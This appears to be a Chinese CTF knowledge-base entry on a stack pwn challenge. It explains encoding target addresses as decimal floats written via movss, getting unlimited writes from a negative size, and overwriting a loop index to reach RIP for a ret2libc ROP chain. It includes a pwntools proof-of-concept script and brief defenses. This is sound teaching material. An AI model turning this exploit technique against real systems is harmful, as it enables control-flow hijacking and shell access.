---
id: ctf-pwn-float-movss-bitpattern-negative-size-unlimited-write
title: 浮点输入栈 PWN：构造十进制小数使 movss 写入的 float32 位模式等于目标值（如 0x4009f3），负数 size 无符号溢出无限写，覆盖栈底循环下标 i 直改 RIP
type: scenario
domain: ctf
path: ctf/pwn
technique: float-movss-bitpattern-arbitrary-u32-stack-write
tags:
- ctf
- pwn
- stack
- float
- ieee754
- movss
- integer-overflow
- rop
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1301
  verified_at: '2026-12-15T11:00:25+08:00'
  notes: 已对照原文核对；原文 floatpwn 思路（movss 写 float32 位模式、小数点后45位、负数 size 无符号溢出、覆盖栈底 i 跳过 ebp 改 rip、ret2libc 泄 libc）与 PoC 一致，图 21 回显 flag；dedup 候选中 binary-pwn-stack-snprintf-return-length-read-overflow 为 related 不同 sink；非组件类无版本字段（libc6_2.27-3ubuntu1 为题目环境）。
url: /docs/ctf/pwn/ctf-pwn-float-movss-bitpattern-negative-size-unlimited-write/
draft: false
kb_aliases:
- floatpwn
- movss 写位模式
- 浮点输入 ROP
- 负数 size 无限写
- IEEE754 位模式构造
- 小数点后 45 位
---

## 一句话结论

题目把用户输入的十进制浮点数经 `movss` 写进栈上数组；构造特定十进制小数可使该 float32 的内存位模式恰好等于目标 32 位值（如 ROP gadget 地址 0x4009f3），从而像写整数一样写栈；再对 size 输入负数触发无符号整数溢出获得无限次写入，把位于栈底附近的循环下标 `i` 覆盖成 10~12 直接跳过 ebp 改到 rip，铺出 ret2libc ROP 链拿 shell。

## 原理

- **float 位模式可控**：x86 `movss` 把单精度浮点直接写入内存 4 字节。十进制串由 libc `strtof/atof/scanf("%f")` 解析成 IEEE-754 float32；对于远小于 1 的数（如 `0.000…<数值>`），其尾数位就由紧跟小数点后那一串有效数字决定——把目标整数（<2^24）放到「小数点后约 45 个 0」之后、尾部补 0，解析出的 float32 内存位模式即该整数值（原文作者用二分法确认小数点后 45 位之前可忽略、从 45 位起有效；构造形如 `"0." + num.rjust(45,"0").ljust(0x62,"0")`）。
- **负数 size 无符号溢出**：size 提示读入后参与循环边界（无符号 size_t）：传负数（原文 `-1.9999`）转无符号后变成巨大值 → 可以无限次继续写。
- **覆盖栈底循环下标**：控制写入位置的循环变量 `i` 在栈空间底部/相邻，写够距离后覆盖 `i` 本身；把 `i` 改成 10~12 即可略过 saved ebp 直接落到 rip 位置，使后续写入落到返回地址，铺 ROP。
- 之后是标准 ret2libc：`pop rdi; ret` + `__libc_start_main@got` + `puts@plt` 泄 libc，再 `read` 写 `/bin/sh` 与 `system` 到 bss 并调用。

## 触发条件

- 程序读入十进制浮点（`scanf("%f")`/atof）并把结果 movss 存栈数组，允许任意十进制串。
- size/长度参与循环且未做有符号检查（负数可溢出成无符号大数）。
- 循环下标/数组尾部与返回地址同栈、可通过下标变量自举改写。

## 利用步骤

1. 逆向后确认：浮点数组写入路径（movss）、size 的整数类型、循环下标 i 与 rip 的栈相对位置。
2. 写「任意 32 位值」的十进制：`num = str(target_int).rjust(45,'0').ljust(0x62,'0')`，输入 `"0." + num`（目标 <2^24 时一一对应；不等可微调尾部）。
3. 输入负数 size（如 `-1.9999`）→ 无符号溢出 → 无限写。
4. 写完 13 个占位 float 后，把循环下标 `i` 写成 10~12，略过 ebp，后续 float 即写入 rip。
5. 依次写 ROP：pop rdi;ret → __libc_start_main@got → puts@plt → pop rdi;ret → 0 → pop rsi;r15;ret → bss → 0 → read@plt → ...；收漏 libc、读入 `/bin/sh` 与 system、触发。

## PoC

```python
from pwn import *
context.arch = "amd64"
sh = remote(HOST, PORT)

def inputFloat(num):
    sh.recv(); sh.send(num); sh.recv(); sh.sendline()

def inputRop(num):
    num = str(num).rjust(45, "0").ljust(0x62, "0")   # 45 位前忽略，有效位从 0.000... 之后开始
    inputFloat("0." + num)
    inputFloat("0")

sh.recv(); sh.sendline("-1.9999")                    # 负数 size -> 无符号溢出
for _ in range(13): inputFloat("111")
inputFloat("13"); inputFloat("13")                    # 覆盖循环下标 i
# 之后 inputRop(pop_rdi); inputRop(__libc_start_main_got); inputRop(puts_plt); ...
```

## 变体与关联

- 变体：目标值 ≥2^24 时不能直接编码进尾数 24 位，可拆多次写或结合算术；用 `double` 时尾数 52 位，精确度更高。
- 关联：[[ctf-pwn-hexfloat-strtoull-parser-differential]]（float/整数解析器差异）、[[ctf-pwn-array-tail-offbyone-overwrite-loop-index-libc-leak-rop]]（覆盖循环下标/数组尾改控制流）。
- 边界：程序若把输入先转成 int 再转 float，或 size 有边界检查，即失效。

## 检测与防御

- （CTF 型）看到浮点输入 + movss 写栈 + 可控 size，先想 float 位模式映射。
- 防御：边界检查用无符号并校验上界；限制输入长度/范围；不用二进制浮点承载地址类数据；开启栈保护与 PIE。
